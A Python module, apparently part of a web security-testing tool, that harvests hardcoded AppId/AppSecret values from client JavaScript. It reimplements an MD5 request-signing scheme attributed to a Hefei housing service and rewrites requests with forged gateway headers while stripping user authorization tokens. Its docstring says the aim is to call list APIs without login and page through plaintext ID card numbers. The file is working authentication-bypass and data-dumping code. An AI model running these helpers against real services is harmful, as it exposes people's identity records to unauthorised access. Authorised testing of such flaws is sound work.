# -*- coding: utf-8 -*-
"""Discover client-side AppId/AppSecret signing material (unauth list class).

Covers vulns like 合肥住房: hardcoded AppId/AppSecret + MD5(sign) headers allow
calling business getpagelist APIs without user Authorization, dumping plaintext
id cards via pagination.

Never ships live secrets — only discovers from project JS / optional HAR.
"""
from __future__ import annotations

import copy
import hashlib
import json
import re
import time
import uuid
from pathlib import Path
from typing import Any, Dict, List, Optional, Tuple

SKIP_DIR_NAMES = frozenset({
    'node_modules', '.git', 'OUTPUT', 'CRBD_validation', '__pycache__',
    'dist', 'build', '.svn', 'vendor', '@babel',
})

APP_ID_RE = re.compile(
    r"""['"]?AppId['"]?\s*[:=]\s*['"]([A-Za-z0-9_\-]{8,64})['"]"""
    r"""|appId\s*[:=]\s*['"]([A-Za-z0-9_\-]{8,64})['"]"""
    r"""|APP_ID\s*=\s*['"]([A-Za-z0-9_\-]{8,64})['"]""",
    re.I,
)
APP_SECRET_RE = re.compile(
    r"""['"]?AppSecret['"]?\s*[:=]\s*['"]([^'"]{16,512})['"]"""
    r"""|APP_SECRET\s*=\s*['"]([^'"]{16,512})['"]"""
    r"""|appSecret\s*[:=]\s*['"]([^'"]{16,512})['"]""",
    re.I,
)
DQ_RE = re.compile(
    r"""['"]?DQ['"]?\s*[:=]\s*['"]([A-Za-z0-9_\-]{1,16})['"]""",
    re.I,
)
UKEY_HINT_RE = re.compile(r'\buKey\b|\bukey\b', re.I)
SIGN_HINT_RE = re.compile(r'\bsign\b.*md5|md5.*\bsign\b|compute_sign|getSign', re.I)


def _iter_js_files(root: Path, *, limit: int = 500) -> List[Path]:
    out: List[Path] = []
    if not root.is_dir():
        return out
    for p in root.rglob('*'):
        if not p.is_file():
            continue
        if p.suffix.lower() not in {'.js', '.ts', '.jsx', '.tsx'}:
            continue
        if any(part in SKIP_DIR_NAMES for part in p.parts):
            continue
        out.append(p)
        if len(out) >= limit:
            break
    return out


def _first_group(m: re.Match) -> Optional[str]:
    for g in m.groups():
        if g:
            return g
    return None


def discover_client_sign_material(
    *,
    project_dir: Path,
    pack: Optional[Path] = None,
) -> Dict[str, Any]:
    """Scan decompiled JS for AppId/AppSecret/DQ client-sign material."""
    project_dir = Path(project_dir)
    app_ids: List[Tuple[str, str]] = []
    secrets: List[Tuple[str, str]] = []
    dqs: List[str] = []
    sign_hint_files = 0
    ukey_hint_files = 0

    for path in _iter_js_files(project_dir):
        try:
            text = path.read_text(encoding='utf-8', errors='replace')
        except OSError:
            continue
        try:
            rel = str(path.relative_to(project_dir))
        except ValueError:
            rel = path.name
        if SIGN_HINT_RE.search(text):
            sign_hint_files += 1
        if UKEY_HINT_RE.search(text):
            ukey_hint_files += 1
        for m in APP_ID_RE.finditer(text):
            v = _first_group(m)
            if v and not any(v == x[0] for x in app_ids):
                app_ids.append((v, rel))
        for m in APP_SECRET_RE.finditer(text):
            v = _first_group(m)
            if v and len(v) >= 16 and not any(v == x[0] for x in secrets):
                if re.search(r'your[_-]?secret|example|placeholder|xxxx', v, re.I):
                    continue
                secrets.append((v, rel))
        for m in DQ_RE.finditer(text):
            v = m.group(1)
            if v and v not in dqs and v.upper() not in {'TRUE', 'FALSE', 'NULL'}:
                dqs.append(v)

    app_id = app_ids[0][0] if app_ids else None
    app_secret = secrets[0][0] if secrets else None
    dq = dqs[0] if dqs else None
    ok = bool(app_id and app_secret)
    profile = {
        'ok': ok,
        'schema_version': '1.0.0',
        'profile_id': 'md5_json_upper_sorted_v1',
        'app_id': app_id,
        'app_secret': app_secret,
        'dq': dq,
        'credential_source': 'js_literal' if ok else None,
        'app_id_evidence': app_ids[:5],
        'app_secret_evidence': [(s[:12] + '…', src) for s, src in secrets[:5]],
        'sign_hint_files': sign_hint_files,
        'ukey_hint_files': ukey_hint_files,
        'note': (
            'Client AppId/AppSecret enable forged gateway headers without user login'
            if ok else 'no AppId+AppSecret pair found'
        ),
    }
    if pack:
        write_client_sign_profile(Path(pack), profile)
    return profile


def write_client_sign_profile(pack: Path, profile: Dict[str, Any]) -> Path:
    pack = Path(pack)
    pack.mkdir(parents=True, exist_ok=True)
    out = pack / 'client_sign_profile.json'
    safe = dict(profile)
    if safe.get('app_secret'):
        sec = str(safe['app_secret'])
        safe['app_secret_fingerprint'] = hashlib.sha256(sec.encode()).hexdigest()[:16]
        safe['app_secret_present'] = True
    out.write_text(json.dumps(safe, ensure_ascii=False, indent=2), encoding='utf-8')
    return out


def compute_md5_json_upper_sorted_sign(
    *,
    method: str,
    url_path: str,
    timestamp: str,
    ukey: str,
    app_id: str,
    data: Optional[dict],
) -> str:
    """Hefei-housing style MD5(JSON upper-key sorted payload)."""
    o: Dict[str, Any] = {
        'url': '/' + str(url_path).lstrip('/'),
        'timestamp': str(timestamp),
        'appid': str(app_id),
        'ukey': str(ukey),
    }
    if str(method).upper() in {'POST', 'PUT', 'PATCH'}:
        o['data'] = json.dumps(
            data if data is not None else {},
            ensure_ascii=False,
            separators=(',', ':'),
        )
    s = {k.upper(): str(v) for k, v in sorted(o.items())}
    raw = json.dumps(s, ensure_ascii=False, separators=(',', ':')).encode('utf-8')
    return hashlib.md5(raw).hexdigest().upper()


def apply_client_sign_headers(
    test_case: Dict[str, Any],
    material: Dict[str, Any],
    *,
    strip_user_auth: bool = True,
) -> Dict[str, Any]:
    """Attach AppId/AppSecret/uKey/timestamp/sign/DQ; strip user tokens by default."""
    tc = copy.deepcopy(test_case)
    headers = dict(tc.get('headers') or {})
    if strip_user_auth:
        for k in list(headers):
            kl = k.lower()
            if kl in {
                'authorization', 'cookie', 'token', 'x-token', 'x-access-token',
                'access-token', 'accesstoken',
            }:
                headers.pop(k, None)
    app_id = str(material.get('app_id') or '')
    app_secret = str(material.get('app_secret') or '')
    dq = str(material.get('dq') or 'HF')
    ukey = uuid.uuid4().hex
    ts = str(int(time.time()))
    method = str(tc.get('method') or 'GET').upper()
    path = str(tc.get('path') or '/')
    body = tc.get('body_params') if isinstance(tc.get('body_params'), dict) else {}
    if method == 'GET':
        body_for_sign: Optional[dict] = None
    else:
        body_for_sign = body if isinstance(body, dict) else {}
    sign = compute_md5_json_upper_sorted_sign(
        method=method,
        url_path=path,
        timestamp=ts,
        ukey=ukey,
        app_id=app_id,
        data=body_for_sign if body_for_sign is not None else {},
    )
    headers.update({
        'AppId': app_id,
        'AppSecret': app_secret,
        'uKey': ukey,
        'timestamp': ts,
        'sign': sign,
        'DQ': dq,
        'Content-Type': headers.get('Content-Type') or 'application/json;charset=UTF-8',
    })
    tc['headers'] = headers
    tc['client_sign_applied'] = True
    return tc
